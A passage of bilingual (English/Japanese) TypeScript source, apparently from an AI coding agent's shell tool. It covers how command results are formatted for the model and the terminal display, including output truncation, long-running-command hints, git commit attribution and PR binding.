          llmContent += ` Output:\n${result.output}`;
        }
      } else {
        llmContent = 'Command was cancelled by user before it could complete.';
        if (result.output.trim()) {
          llmContent += ` Below is the output before it was cancelled:\n${result.output}`;
        } else {
          llmContent += ' There was no output before it was cancelled.';
        }
      }
    } else {
      // Create a formatted error string for display, replacing the wrapper command
      // with the user-facing command.
      // 表示用に整形したエラー文字列を作る。ラッパー付きのコマンドをユーザー向けのコマンドに置き換える。
      // 【補足】LLM に返す内容は Command / Directory / Output / Error / Exit Code / Signal / PGID の各行から成る。
      // code mode（コード経由のツール呼び出し）では Command 行を省く。
      const finalError = result.error
        ? result.error.message.replace(commandToExecute, this.params.command)
        : '(none)';

      llmContent = [
        ...(getCurrentToolCallSource()?.kind === 'code_mode'
          ? []
          : [`Command: ${this.params.command}`]),
        `Directory: ${this.params.directory || '(root)'}`,
        `Output (stdout and stderr combined): ${result.output || '(empty)'}`,
        `Execution Error: ${finalError}`, // Use the cleaned error string. （整形済みのエラー文字列を使う）
        `Exit Code: ${result.exitCode ?? '(none)'}`,
        `Signal: ${result.signal ?? '(none)'}`,
        `Process Group PGID: ${result.pid ?? '(none)'}`,
      ].join('\n');

      // (Long-run advisory append happens AFTER `truncateToolOutput`
      // below — see the explanation there for why post-truncation.)
      // （長時間実行の助言の追記は下の `truncateToolOutput` の「後」で行う — 切り詰め後にする理由はそちらの説明を参照。）
    }

    // Run attribution outside the aborted/non-aborted branch: a
    // `git commit -m "x" && sleep 999` chain can move HEAD and then
    // time out, leaving the new commit without its attribution note
    // while the stale per-file attribution stays around for a later
    // unrelated commit. attachCommitAttribution already gates on HEAD
    // movement, so it's a no-op when no commit was actually created.
    // A non-null attributionWarning is surfaced on the tool result below
    // (both llmContent and the TUI display) so the user knows their commit
    // succeeded but the per-file git note didn't land — without it, the only
    // signal is a QWEN_DEBUG_LOG_FILE entry the user has likely never set up.
    //
    // 日本語
    // 帰属処理は中断/非中断の分岐の外で実行する: `git commit -m "x" && sleep 999` のようなチェーンは HEAD を
    // 動かした後にタイムアウトしうるので、そうなると新しいコミットに帰属 note が付かず、古いファイル単位の
    // 帰属情報が後の無関係なコミットのために残ってしまう。attachCommitAttribution はすでに HEAD の移動で
    // ゲートしているので、実際にコミットが作られていなければ何もしない。
    // null でない attributionWarning は下でツール結果（llmContent と TUI 表示の両方）に出し、コミット自体は
    // 成功したがファイル単位の git note が付かなかったことをユーザーに知らせる — それが無いと、唯一の手がかりは
    // ユーザーがおそらく設定していない QWEN_DEBUG_LOG_FILE のログだけになる。
    let attributionWarning: string | null = null;
    if (
      !this.config.getShellExecutionSandbox?.() &&
      commitCtx.attributableInCwd
    ) {
      // Registration runs ahead of attribution:
      // `attachCommitAttribution` returns early on the
      // `gitCoAuthor.commit` toggle, but the registry must not depend on
      // it, and an attribution failure must not cost the registration.
      // Registration stays fail-closed: it still
      // requires a `commit:` reflog verb plus HEAD movement against
      // the captured preHead.
      // 登録は帰属処理より先に行う: `attachCommitAttribution` は `gitCoAuthor.commit` の設定が無効なら早期に
      // 戻るが、レジストリはそれに依存してはならず、帰属処理の失敗で登録を失ってもならない。登録は安全側
      // （fail-closed）のままで、reflog の `commit:` 動詞と、取得済み preHead に対する HEAD の移動の両方を要求する。
      // 【補足】ここでの「登録」はセッション中に作られたコミットとして記録すること（destructive-commands.ts の
      // registerSessionCommit）。後続の `git commit --amend` 等を安全と判定する根拠になる。
      await this.trackSessionCommit(cwd, preHead);
      // `git commit --amend` rewrites HEAD in place, so the standard
      // parent-vs-postHead diff (`${postHead}~1..${postHead}`) would
      // span the entire amended commit (the amended commit's parent
      // is the original's parent, so diffing against it lumps both
      // commits' worth of changes). Detect the flag so
      // `getCommittedFileInfo` can switch to `${preHead}..${postHead}`
      // — `preHead` was captured synchronously before spawn and is
      // the pre-amend SHA, so this range captures only the amend
      // delta.
      // `git commit --amend` は HEAD をその場で書き換えるので、標準の親 vs postHead の差分
      // （`${postHead}~1..${postHead}`）は amend 後のコミット全体に及んでしまう（amend 後のコミットの親は元の
      // コミットの親なので、それとの差分は両コミット分の変更をまとめて含む）。フラグを検出して
      // `getCommittedFileInfo` が `${preHead}..${postHead}` に切り替えられるようにする — `preHead` は起動前に
      // 同期的に取得した amend 前の SHA なので、この範囲は amend の差分だけを捉える。
      const isAmend = isAmendCommit(strippedCommand, cwd);
      attributionWarning = await this.attachCommitAttribution(
        cwd,
        preHead,
        isAmend,
      );
    }
    // Intentionally NO `else if (commitCtx.hasCommit)` cleanup branch:
    // commands that match `hasCommit` but not `attributableInCwd`
    // (e.g. `cd /abs/path/to/this/repo && git commit`, `git -C . commit`)
    // can land a commit in our cwd, but we don't know which files were
    // staged — the user may have done a partial `git add A` and left
    // unstaged AI edits to B and C pending. A wholesale
    // `clearAttributions(true)` here would silently lose B and C even
    // though they weren't committed. Leave the singleton alone; the
    // next attributable commit's `attachCommitAttribution` will do a
    // proper partial clear via `clearAttributedFiles`.
    //
    // 日本語
    // 意図的に `else if (commitCtx.hasCommit)` の後片付け分岐を置いていない: `hasCommit` には該当するが
    // `attributableInCwd` には該当しないコマンド（例: `cd /abs/path/to/this/repo && git commit`、`git -C . commit`）は
    // cwd にコミットを作りうるが、どのファイルがステージされたかは分からない — ユーザーは `git add A` だけの
    // 部分的なステージを行い、B と C への AI の編集を未ステージのまま残しているかもしれない。ここで
    // `clearAttributions(true)` で丸ごと消すと、コミットされていない B と C の情報まで黙って失われる。
    // シングルトンには触れず、次の帰属付与可能なコミットの `attachCommitAttribution` が `clearAttributedFiles`
    // で適切に部分的なクリアを行う。

    // Decide whether to emit the long-run advisory. Conditions:
    //   - Process completed under its own steam (no AbortSignal
    //     trigger, no external signal). Specifically:
    //       * Suppressed on aborted (`result.aborted: true`) — covers
    //         the `if (result.aborted)` arm above (timeout / user-
    //         cancel). Their own messaging is enough; a "should have
    //         been background" reminder when the agent already knows
    //         the command didn't complete is noise.
    //       * Suppressed on external signal kills
    //         (`isSignalTermination(result.signal)` with `aborted: false`,
    //         e.g. SIGTERM from container shutdown, k8s eviction, OOM
    //         killer, or sibling reaping the process group). node-pty's
    //         clean-exit signal 0 is normalized to null and does not
    //         suppress this hint. The service only sets
    //         `aborted` when the AbortSignal we passed was triggered,
    //         so external signals fall through to the non-aborted
    //         branch — same rationale as timeout.
    //   - Wall-clock duration ≥ threshold. Measured spawn → resultPromise
    //     settle, intentionally BEFORE the post-processing block below
    //     (truncation I/O, output-file write). The hint reports how long
    //     the COMMAND blocked the agent, not how long the tool call
    //     spent including post-processing — that's the number the agent
    //     should be reasoning about when deciding whether to background
    //     next time. Truncation time is bounded by the temp-dir backend
    //     and isn't representative of the command's actual wait.
    // Fires on both successful and naturally-failed completions since
    // the advice ("next time, background it") is the same in both.
    //
    // 日本語
    // 長時間実行の助言を出すかを決める。条件:
    //   - プロセスが自力で完了した（AbortSignal の発火も外部シグナルも無い）。具体的には:
    //       * 中断（`result.aborted: true`）では抑止 — 上の `if (result.aborted)` 分岐（タイムアウト / ユーザーの
    //         キャンセル）が該当する。それぞれのメッセージで十分で、コマンドが完了しなかったとエージェントが
    //         すでに知っているのに「バックグラウンドにすべきだった」と促すのはノイズである。
    //       * 外部シグナルによる kill（`aborted: false` で `isSignalTermination(result.signal)`。例: コンテナ停止、
    //         k8s の退避、OOM killer、兄弟プロセスによるプロセスグループの回収による SIGTERM）では抑止。node-pty の
    //         正常終了シグナル 0 は null に正規化されるので、この助言を抑止しない。サービスが `aborted` を立てるのは
    //         我々が渡した AbortSignal が発火したときだけなので、外部シグナルは非中断の分岐に進む — 理由は
    //         タイムアウトと同じ。
    //   - 実時間での経過が しきい値 以上。計測は起動 → resultPromise 確定までで、意図的に下の後処理ブロック
    //     （切り詰めの I/O、出力ファイルの書き込み）より「前」で区切る。この助言が報告するのは、後処理を含む
    //     ツール呼び出し全体の時間ではなく、「コマンドが」エージェントをブロックした時間であり、次回
    //     バックグラウンドにするかを判断する際にエージェントが考えるべき数値である。切り詰めの時間は一時
    //     ディレクトリのバックエンドに依存し、コマンドの実際の待ち時間を代表しない。
    // 助言（「次回はバックグラウンドで」）はどちらでも同じなので、成功時と自然な失敗時の両方で出す。
    const elapsedMs = performance.now() - executionStartTime;
    // When the timeout is disabled (effectiveTimeout === 0) there is no
    // meaningful "half the timeout" threshold: `longRunThresholdFor(0)` would
    // return its 1000ms floor and fire the hint on every foreground command
    // over ~1s. Suppress the long-run hint entirely in that case.
    // タイムアウトが無効（effectiveTimeout === 0）のときは「タイムアウトの半分」というしきい値に意味が無い:
    // `longRunThresholdFor(0)` は下限の 1000ms を返し、約 1 秒を超えるすべてのフォアグラウンドコマンドで
    // 助言が出てしまう。その場合は助言を完全に抑止する。
    const longRunThreshold =
      effectiveTimeout === 0 ? null : longRunThresholdFor(effectiveTimeout);
    const shouldAppendLongRunHint =
      longRunThreshold !== null &&
      !result.aborted &&
      !isSignalTermination(result.signal) &&
      elapsedMs >= longRunThreshold;
    // Observability: the hint decision is otherwise invisible. If a
    // user reports "my 65s command didn't get the hint" or "5s command
    // got the hint", the debug log shows which suppression branch fired
    // (aborted / signal / under-threshold) plus the actual elapsed and
    // computed threshold. No PII — just timing + result flags.
    // 可観測性: 助言を出すかの判断はそのままでは見えない。「65 秒のコマンドで助言が出なかった」「5 秒の
    // コマンドで出た」と報告されたとき、デバッグログでどの抑止分岐（aborted / signal / しきい値未満）が働いたかと、
    // 実際の経過時間・計算したしきい値が分かる。個人情報は含まない — 時間と結果のフラグだけ。
    debugLogger.debug(
      `long-run hint: elapsed=${Math.round(elapsedMs)}ms threshold=${longRunThreshold === null ? 'disabled' : `${longRunThreshold}ms`} ` +
        `aborted=${result.aborted} signal=${result.signal} → ${shouldAppendLongRunHint ? 'fire' : 'suppress'}`,
    );

    // returnDisplayMessage build order — chronologically:
    //   1. Initial value: in debug mode, snapshot of pre-truncation
    //      `llmContent`; in non-debug mode, terse output-or-status.
    //   2. Truncation block (below) appends `Output too long and was
    //      saved to: <path>` if truncation fired (BOTH modes).
    //   3. Long-run hint append (further below) appends the hint
    //      itself with append-style re-sync (BOTH modes), so the user
    //      sees the same advisory the agent does — otherwise the
    //      agent would suddenly suggest `is_background: true` with no
    //      visible trigger in the TUI.
    // The pre-existing debug snapshot is captured here (pre-truncation,
    // pre-hint); both subsequent steps APPEND to it rather than
    // replacing, so all information accumulates rather than being lost
    // when later steps fire.
    //
    // 日本語
    // returnDisplayMessage（TUI 向け表示文）の組み立て順 — 時系列で:
    //   1. 初期値: デバッグモードでは切り詰め前の `llmContent` のスナップショット、非デバッグモードでは
    //      簡潔な出力またはステータス。
    //   2. 切り詰めブロック（下）: 切り詰めが起きたら `Output too long and was saved to: <path>` を追記（両モード）。
    //   3. 長時間実行の助言の追記（さらに下）: 助言自体を追記形式で同期させる（両モード）ので、ユーザーにも
    //      エージェントと同じ助言が見える — さもないと、TUI 上に何のきっかけも見えないのにエージェントが突然
    //      `is_background: true` を提案することになる。
    // 既存のデバッグ用スナップショットはここで取る（切り詰め前・助言前）。以降の 2 段階はどちらも置き換えではなく
    // 「追記」するので、後の段階が動いても情報は失われず蓄積される。
    let returnDisplayMessage = '';
    if (this.config.getDebugMode()) {
      returnDisplayMessage = llmContent;
    } else {
      if (result.output.trim()) {
        returnDisplayMessage = wasTimeout
          ? `${timeoutSummary}\n${result.output}`
          : result.output;
      } else {
        if (result.aborted) {
          returnDisplayMessage = wasTimeout
            ? `${timeoutSummary} There was no output before it timed out.`
            : wasPromoteRefused
              ? 'Command finished before background-promote could be honoured.'
              : 'Command cancelled by user.';
        } else if (isSignalTermination(result.signal)) {
          returnDisplayMessage = `Command terminated by signal: ${result.signal}`;
        } else if (result.error) {
          returnDisplayMessage = `Command failed: ${getErrorMessage(
            result.error,
          )}`;
        } else if (result.exitCode !== null && result.exitCode !== 0) {
          returnDisplayMessage = `Command exited with code: ${result.exitCode}`;
        }
        // If output is empty and command succeeded (code 0, no error/signal/abort),
        // returnDisplayMessage will remain empty, which is fine.
        // 出力が空でコマンドが成功した（コード 0、エラー/シグナル/中断なし）場合、returnDisplayMessage は空のままで問題ない。
      }
    }

    let persistedOutputFiles: string[] | undefined;
    let outputBudgetApplied = false;

    // The advisory and attribution warning are appended after the truncation
    // below (deliberately outside the truncation envelope — see the append
    // loop), so their size comes out of the body budget here: the marker
    // asserts the ASSEMBLED string fits the declared budget, and a body that
    // fits whole must still fit once they land. The reservation counts every
    // model-facing notice; the record-artifact reminder is not shown in the TUI.
    //
    // 日本語
    // 助言と帰属情報の警告は下の切り詰めの後に追記される（意図的に切り詰めの包み（envelope）の外 — 追記ループ参照）
    // ので、そのサイズはここで本文の予算から差し引く。マーカーは「組み立て後の」文字列が宣言した予算に収まることを
    // 保証するものであり、丸ごと収まる本文は、それらが付いた後でも収まらなければならない。予約にはモデル向けの
    // 通知をすべて含める。record_artifact のリマインダーは TUI には表示されない。
    const longRunHint = shouldAppendLongRunHint
      ? buildLongRunningForegroundHint(elapsedMs)
      : null;
    const recordArtifactReminder = (await this.shouldRemindToRecordArtifact(
      result,
    ))
      ? SHELL_RECORD_ARTIFACT_REMINDER
      : null;
    // Only a run that reached the binding gate can miss a binding; a failed
    // or cancelled create produced no PR to register.
    // 紐付けを取りこぼしうるのは、紐付けゲートに到達した実行だけ。失敗・キャンセルされた create は登録すべき PR を作っていない。
    const prBindingDirectoryNotice =
      ghPrCreateDirectory.kind === 'opaque' &&
      (!result.aborted || wasPromoteRefused) &&
      result.exitCode === 0
        ? SHELL_PR_BINDING_DIRECTORY_NOTICE
        : null;
    const appendedMetadata = [
      longRunHint,
      attributionWarning,
      prBindingDirectoryNotice,
    ].filter((s): s is string => s !== null);
    const modelNotices = [...appendedMetadata, recordArtifactReminder].filter(
      (s): s is string => s !== null,
    );
    const appendedMetadataChars = modelNotices.reduce(
      (total, s) => total + APPENDED_METADATA_SEPARATOR.length + s.length,
      0,
    );

    // A capture-bound discard leaves llmContent a retained prefix, so the
    // pre-reduction size is unrecoverable: declare it unknown, not the bound.
    // 取り込み上限で破棄が起きると llmContent は保持された先頭部分だけになり、縮小前のサイズは復元できない。
    // その場合は上限値ではなく「不明（null）」と申告する。
    const rawOutputSize =
      rawCapture || result.outputCaptureLimitExceeded
        ? null
        : measureToolOutput(llmContent);

    // Raw capture owns full output; result.output is only a bounded preview.
    // Otherwise truncate large output and save full content to a temp file.
    // raw capture が完全な出力を持つ場合、result.output は上限付きのプレビューにすぎない。
    // それ以外では、大きな出力を切り詰め、完全な内容を一時ファイルに保存する。
    // 【補足】コンテキストウィンドウ（トークン）を出力で溢れさせないための重要な処理。
    if (!rawCapture && typeof llmContent === 'string') {
      const originalLlmContent = llmContent;
      const outputThreshold = getShellOutputThreshold(this.config);
      // Clamp at 1: truncateToolOutput returns the body untouched on
      // threshold <= 0, so an explicit threshold smaller than the reserved
      // metadata (the setting has no schema minimum) would stand the pass
      // down while outputBudgetApplied below still vouches for the body —
      // leaving the failure path, whose only bound is that marker, unbounded.
      // Cap the reservation at half the threshold: a sub-advisory explicit
      // threshold would otherwise spend the whole budget on the reservation
      // and leave a 1-char preview, dropping the trailing exit-code line
      // the head-and-tail preview exists to keep. The assembled string can
      // exceed the declared budget in that corner — a ~510-char truncation
      // header already does on its own — but it stays bounded.
      //
      // 日本語
      // 下限を 1 にする: truncateToolOutput はしきい値 <= 0 だと本文をそのまま返すので、予約したメタデータより
      // 小さい明示的なしきい値（設定にスキーマ上の最小値が無い）だと切り詰めが行われず、それでも下の
      // outputBudgetApplied は本文を保証してしまう — 唯一の上限がそのマーカーである失敗経路が無制限になる。
      // 予約はしきい値の半分までに制限する: 助言より小さい明示的なしきい値だと、そうしなければ予算全体を予約に
      // 使い 1 文字のプレビューしか残らず、先頭と末尾を残すプレビューの目的である末尾の終了コード行が落ちてしまう。
      // その極端なケースでは組み立て後の文字列が宣言した予算を超えうる（約 510 文字の切り詰めヘッダーだけでも超える）が、
      // 有界には保たれる。
      const bodyBudgetChars = Math.max(
        1,
        outputThreshold -
          Math.min(appendedMetadataChars, Math.floor(outputThreshold / 2)),
      );
      const truncatedResult = await truncateToolOutput(
        this.config,
        ShellTool.Name,
        llmContent,
        // Per-tool char budget: ShellTool.maxOutputChars minus the metadata
        // reserved above. keep='both' preserves the command's start AND its
        // trailing exit/error summary
        // (where shell failures report). Kept in-tool (not deferred to the
        // scheduler) so the long-run hint below is appended OUTSIDE the
        // truncation envelope; the scheduler's sentinel makes its later pass a
        // no-op here. lines: Infinity keeps this char-only so the global line
        // cap can't undercut the effective Shell char budget — many short lines
        // (e.g. `find /`, `ls -R`) would otherwise truncate while chars remain.
        //
        // 日本語
        // ツールごとの文字数予算: ShellTool.maxOutputChars から上で予約したメタデータ分を引いた値。keep='both' は
        // コマンド出力の先頭と、末尾の終了コード/エラー要約（シェルの失敗が報告される場所）の両方を残す。
        // スケジューラに任せず、このツール内で行うので、下の長時間実行の助言は切り詰めの包みの「外」に追記される。
        // スケジューラの番兵（sentinel）により、後段のスケジューラによる切り詰めはここでは何もしない。
        // lines: Infinity で文字数のみの判定にし、全体の行数上限が実効的なシェルの文字数予算を下回らないようにする —
        // さもないと、多数の短い行（例: `find /`、`ls -R`）で文字数に余裕があるのに切り詰められてしまう。
        {
          layer: 'producer',
          source: this.config.isTruncateToolOutputThresholdExplicit?.()
            ? 'explicit'
            : 'per_tool',
          threshold: bodyBudgetChars,
          previewChars: Math.min(4000, bodyBudgetChars),
          keep: 'both',
          lines: Number.POSITIVE_INFINITY,
        },
      );

      if (truncatedResult.outputFile) {
        persistedOutputFiles = [truncatedResult.outputFile];
        llmContent = truncatedResult.content;
        returnDisplayMessage +=
          (returnDisplayMessage ? '\n' : '') +
          `Output too long and was saved to: ${truncatedResult.outputFile}`;
      } else if (truncatedResult.content !== originalLlmContent) {
        persistedOutputFiles = [];
        llmContent = truncatedResult.content;
      }

      // Set even when nothing was cut: the scheduler's generic gate sits BELOW
      // this budget by default, so an unmarked body inside it gets re-bounded
      // there under a stricter head-only policy.
      // 何も切り詰めなかった場合でも立てる: スケジューラの汎用ゲートは既定でこの予算より「下」にあるので、
      // 印の無い本文は、予算内でもそこでより厳しい「先頭のみ」の方針で再度制限されてしまう。
      outputBudgetApplied = true;
    }

    // Append the metadata AFTER truncation so it isn't wrapped in
    // `truncateToolOutput`'s "Truncated part of the output" header (which the
    // LLM might misread as part of the command's own output). These are
    // process metadata about the command — how long it blocked the agent, or
    // that its commit landed but the per-file attribution note didn't — not
    // command output, so they belong outside the truncation envelope. Both
    // llmContent (so the agent can react) and returnDisplayMessage (so the
    // human waiting in the TUI sees the same cue) get them, append-style,
    // preserving any pre-existing display content (debug snapshot, truncation
    // marker line, status line).
    //
    // Today shell.ts only emits string llmContent; the type union also allows
    // structured `Part[]` content, in which case the metadata silently
    // disappears here. Encoding it as a Part would require deciding on a
    // rendering convention, and structured llmContent isn't on the roadmap.
    // Revisit if someone adds a non-string return path.
    //
    // 日本語
    // メタデータは切り詰めの「後」に追記し、`truncateToolOutput` の「Truncated part of the output」ヘッダー
    // （LLM がコマンド自身の出力の一部と誤読しうる）で包まれないようにする。これらはコマンドに関するプロセスの
    // メタデータ — エージェントをどれだけブロックしたか、コミットは成功したがファイル単位の帰属 note は付かなかった、
    // など — であってコマンドの出力ではないので、切り詰めの包みの外に置くべきである。llmContent（エージェントが
    // 反応できるように）と returnDisplayMessage（TUI で待つ人間にも同じ手がかりが見えるように）の両方に、
    // 既存の表示内容（デバッグ用スナップショット、切り詰めマーカー行、ステータス行）を保ったまま追記する。
    //
    // 現状 shell.ts は文字列の llmContent しか出さない。型のユニオンは構造化された `Part[]` も許すが、その場合
    // メタデータはここで黙って消える。Part として表現するには描画の約束事を決める必要があり、構造化 llmContent は
    // ロードマップに無い。文字列以外を返す経路を誰かが追加したら見直すこと。
    for (const metadata of appendedMetadata) {
      if (typeof llmContent === 'string') {
        llmContent += `${APPENDED_METADATA_SEPARATOR}${metadata}`;
        returnDisplayMessage +=
          (returnDisplayMessage ? APPENDED_METADATA_SEPARATOR : '') + metadata;
      }
    }

    // When `result.error` is set, `coreToolScheduler` builds the
    // model-facing functionResponse from `error.message`, NOT from
    // `llmContent` (see `convertToFunctionResponse` and the error
    // branch in scheduler's success/error split). So if a long
    // command hits this path the hint we appended to llmContent above
    // would be silently dropped before reaching the agent. Append the
    // hint to error.message too so the advisory survives whichever
    // branch the scheduler takes.
    //
    // Note on reach: `ShellExecutionResult.error` includes PTY resource
    // failures as well as SPAWN / setup failures; non-zero exits leave it
    // null. Resource failures retain the bounded output body below. Real
    // spawn failures (ENOENT, permission denied) typically resolve in
    // <1s, so the elapsed >= threshold + spawn-error combination is
    // rare. The preservation is here for the slow-spawn edge cases
    // (PTY init dragging, remote-fs exec syscalls, security scanners
    // interposing) where the rare path could still trigger and the
    // hint would otherwise vanish.
    //
    // Use a `---` divider line so downstream consumers of
    // `error.message` (firePostToolUseFailureHook, telemetry grouping,
    // SIEM alerting, hook-side error parsers) have an unambiguous
    // boundary they can split on rather than getting ~400 chars of
    // advisory text mixed inline with the original error body.
    //
    // 日本語
    // `result.error` が設定されている場合、`coreToolScheduler` はモデル向けの functionResponse を `llmContent` では
    // なく `error.message` から組み立てる（`convertToFunctionResponse` と、スケジューラの成功/エラー分岐の
    // エラー側を参照）。そのため長時間コマンドがこの経路に来ると、上で llmContent に追記した助言はエージェントに
    // 届く前に黙って落ちる。error.message にも助言を追記し、スケジューラがどちらの分岐を取っても助言が残るようにする。
    //
    // 適用範囲について: `ShellExecutionResult.error` には PTY のリソース失敗に加えて、起動 / 準備の失敗も含まれる。
    // 0 以外の終了コードでは null のまま。リソース失敗は下で上限付きの出力本文を保持する。本当の起動失敗
    // （ENOENT、権限拒否）は通常 1 秒未満で確定するので、経過時間 >= しきい値 かつ起動エラーという組み合わせはまれ。
    // ここでの保持は、起動が遅いという端のケース（PTY 初期化の遅延、リモートファイルシステムでの exec システムコール、
    // 割り込むセキュリティスキャナ）で、まれな経路が発生して助言が消えてしまうのを防ぐためにある。
    //
    // `---` の区切り行を使い、`error.message` の下流の利用者（firePostToolUseFailureHook、テレメトリのグループ化、
    // SIEM のアラート、フック側のエラーパーサ）が、元のエラー本文に約 400 文字の助言が混ざった状態ではなく、
    // 明確な境界で分割できるようにする。
    // 【補足】executionError は次の優先順で決まる: タイムアウト → result.error（起動/PTY 失敗）→
    // シグナル終了または終了コードによる失敗 → エラー無し（空オブジェクト）。
    const isPtyResourceFailure =
      isNodeError(result.error) && result.error.code === 'QWEN_PTY_WRITE_LIMIT';
    const executionError = timeoutSummary
      ? {
          error: {
            message: timeoutSummary,
            type: ToolErrorType.EXECUTION_TIMEOUT,
          },
        }
      : result.error
        ? {
            error: {
              message: isPtyResourceFailure
                ? typeof llmContent === 'string'
                  ? llmContent
                  : returnDisplayMessage
                : result.error.message +
                  (longRunHint ? `\n\n---\n${longRunHint}` : ''),
              type: ToolErrorType.SHELL_EXECUTE_ERROR,
            },
          }
        : (!result.aborted && isSignalTermination(result.signal)) ||
            isShellExitError(this.params.command, result.exitCode)
          ? {
              error: {
                // Schedulers use error.message as the model-facing response.
                // スケジューラは error.message をモデル向けの応答として使う。
                message:
                  typeof llmContent === 'string'
                    ? llmContent
                    : returnDisplayMessage,
                type: ToolErrorType.SHELL_EXECUTE_ERROR,
              },
            }
          : {};

    // Shell cannot see which files the command wrote. Ask only the model,
    // after truncation, and not on a failure the scheduler reports via error.message.
    // シェルにはコマンドがどのファイルを書いたかが見えない。切り詰め後に、モデルにだけ（TUI 表示には出さず）尋ねる。
    // スケジューラが error.message で報告する失敗時には出さない。
    if (recordArtifactReminder && typeof llmContent === 'string') {
      llmContent += `${APPENDED_METADATA_SEPARATOR}${recordArtifactReminder}`;
    }

    // 【補足】最終的な ToolResult。llmContent は LLM へ返す内容、returnDisplay は TUI 等の表示用の構造化データ
    // （type: 'shell_result'。outcome は timed_out / cancelled / failed / completed のいずれか）。
    return {
      llmContent,
      rawOutputSize,
      // `rawCapture` alone may still carry the complete output in its bounded
      // preview; only a capture-bound discard means the body was cut.
      // `rawCapture` があるだけなら上限付きプレビューに完全な出力が入っている可能性がある。本文が切られたことを
      // 意味するのは、取り込み上限による破棄があった場合だけ。
      ...(result.outputCaptureLimitExceeded
        ? { truncatedByProducer: true }
        : {}),
      returnDisplay: {
        type: 'shell_result',
        version: 1,
        text: returnDisplayMessage,
        output: result.output,
        directory: cwd,
        exitCode: result.exitCode,
        signal: result.signal,
        pid: result.pid ?? null,
        error:
          timeoutSummary ??
          (result.error
            ? result.error.message.replace(
                commandToExecute,
                this.params.command,
              )
            : null),
        outcome: wasTimeout
          ? 'timed_out'
          : result.aborted && !wasPromoteRefused
            ? 'cancelled'
            : result.error ||
                isSignalTermination(result.signal) ||
                isShellExitError(this.params.command, result.exitCode)
              ? 'failed'
              : 'completed',
        notices: appendedMetadata,
        truncated: false,
        outputFiles: persistedOutputFiles ?? [],
      },
      ...(persistedOutputFiles !== undefined ? { persistedOutputFiles } : {}),
      ...(outputBudgetApplied ? { outputBudgetApplied } : {}),
      // A user cancel kills the process group but returns a normal result, so
      // tell the scheduler its work did not finish.
      // ユーザーのキャンセルはプロセスグループを kill するが通常の結果を返すので、作業が完了しなかったことを
      // スケジューラに伝える。
      ...(result.aborted && !wasTimeout && !wasPromoteRefused
        ? { interruptedBeforeCompletion: true }
        : {}),
      ...executionError,
    };
  }

  /**
   * The model only sees this after a command that may have written a file.
   * Disabled sessions have no record_artifact tool. Commands the AST proves
   * read-only did not create one.
   *
   * 日本語
   * モデルがこのリマインダーを目にするのは、ファイルを書いた可能性のあるコマンドの後だけ。無効化されたセッションには
   * record_artifact ツールが無い。AST で読み取り専用と証明できるコマンドは成果物を作っていない。
   * 【補足】失敗・中断・シグナル終了したコマンドでも false。AST 判定が例外を投げたら安全側（true = 促す）に倒す。
   */
  private async shouldRemindToRecordArtifact(
    result: ShellExecutionResult,
  ): Promise<boolean> {
    if (this.config.isRecordArtifactEnabled?.() !== true) return false;
    if (
      result.aborted ||
      result.error ||
      isSignalTermination(result.signal) ||
      isShellExitError(this.params.command, result.exitCode)
    ) {
      return false;
    }
    try {
      const readOnly = await isShellCommandReadOnlyASTInDirectory(
        stripShellWrapper(this.params.command),
        this.params.directory || this.config.getTargetDir(),
      );
      return !readOnly;
    } catch {
      return true;
    }
  }

  /**
   * Best-effort PR binding for agents that create PRs via `gh pr create` in
   * the shell (the GitDialog binds at creation; this covers the shell path).
   * Writes the session's PR sidecar directly, mirroring the worktree sidecar
   * pattern; a failure must never shadow the tool result. gh itself is the
   * attribution authority: the binding is the PR gh resolves for the working
   * branch, accepted only when it is OPEN, this command's output carries
   * gh's URL, the pre-run fetch proved the branch's prior state, and the
   * number differs from the pre-run snapshot — command/output text alone
   * cannot attribute a printed URL to gh's own execution, and a retry that
   * passes the execution gate (`gh pr create || gh pr view`) resolves the
   * branch's EXISTING PR, which the pre-run snapshot declines. The
   * pre-state proof is per-session: two sessions sharing one checkout can
   * still race inside the snapshot→bind window, which this gate does not
   * serialize.
   *
   * `cwd` is the ATTRIBUTION directory, not necessarily the launch one: the
   * caller resolves the command's static `cd` chain first (see
   * `resolveGhPrCreateDirectory`) and snapshots the same directory, so a
   * `cd <worktree> && gh pr create` without the `directory` param attributes
   * the worktree's branch rather than the launch branch's.
   *
   * Scope (by design): only a FOREGROUND run that settled in this call —
   * an uninterrupted one, or one whose promote was refused because the
   * child had already exited — reaches this gate. A run promoted to the
   * background mid-flight and an `is_background: true` run settle through
   * the background registry, whose output streams to a file and whose
   * pre-run snapshot was never taken; they are not bound live, and the
   * transcript is deliberately not a recovery source (no gh-side
   * attribution). Such a PR binds through `/review <N>`, `/verify-pr <N>`,
   * or the worktree `pr-<N>` convention — the last only when the daemon
   * created the worktree and wrote its sidecar; a plain `git worktree add`
   * writes none, so backfill does NOT recover that shape.
   *
   * 日本語
   * シェル内で `gh pr create` により PR を作るエージェント向けの、ベストエフォートな PR 紐付け（GitDialog は作成時に
   * 紐付けるので、これはシェル経路を補う）。worktree のサイドカーと同じ方式で、セッションの PR サイドカー
   * ファイルに直接書き込む。失敗がツール結果を覆い隠すことがあってはならない。帰属の判断基準は gh 自身である:
   * 紐付けるのは gh が作業ブランチについて解決する PR で、受け入れるのは次をすべて満たす場合だけ —
   * OPEN 状態である、このコマンドの出力に gh の URL が含まれる、実行前の取得でブランチの以前の状態が証明されている、
   * 番号が実行前のスナップショットと異なる。コマンドや出力のテキストだけでは、表示された URL を gh 自身の実行に
   * 帰属させられないし、実行ゲートを通る再試行（`gh pr create || gh pr view`）はブランチの「既存の」PR を解決するが、
   * それは実行前のスナップショットで弾かれる。事前状態の証明はセッション単位なので、1 つのチェックアウトを共有する
   * 2 つのセッションはスナップショット→紐付けの区間内で競合しうるが、このゲートはそれを直列化しない。
   *
   * `cwd` は「帰属先」ディレクトリであって、起動ディレクトリとは限らない: 呼び出し側はまずコマンドの静的な `cd`
   * 連鎖を解決し（`resolveGhPrCreateDirectory` 参照）、同じディレクトリでスナップショットを取るので、`directory`
   * パラメータ無しの `cd <worktree> && gh pr create` は起動ブランチではなく worktree のブランチに帰属する。
   *
   * 範囲（設計上）: このゲートに到達するのは、この呼び出し内で確定した「フォアグラウンド」実行だけ — 中断されな
   * かったもの、または子プロセスがすでに終了していたため昇格が拒否されたもの。実行途中でバックグラウンドに昇格した
   * 実行や `is_background: true` の実行は、出力をファイルにストリームし実行前スナップショットを取っていない
   * バックグラウンドレジストリ経由で確定する。それらはその場では紐付けられず、トランスクリプトも意図的に復旧元に
   * しない（gh 側の帰属が無いため）。そのような PR は `/review <N>`、`/verify-pr <N>`、または worktree の `pr-<N>`
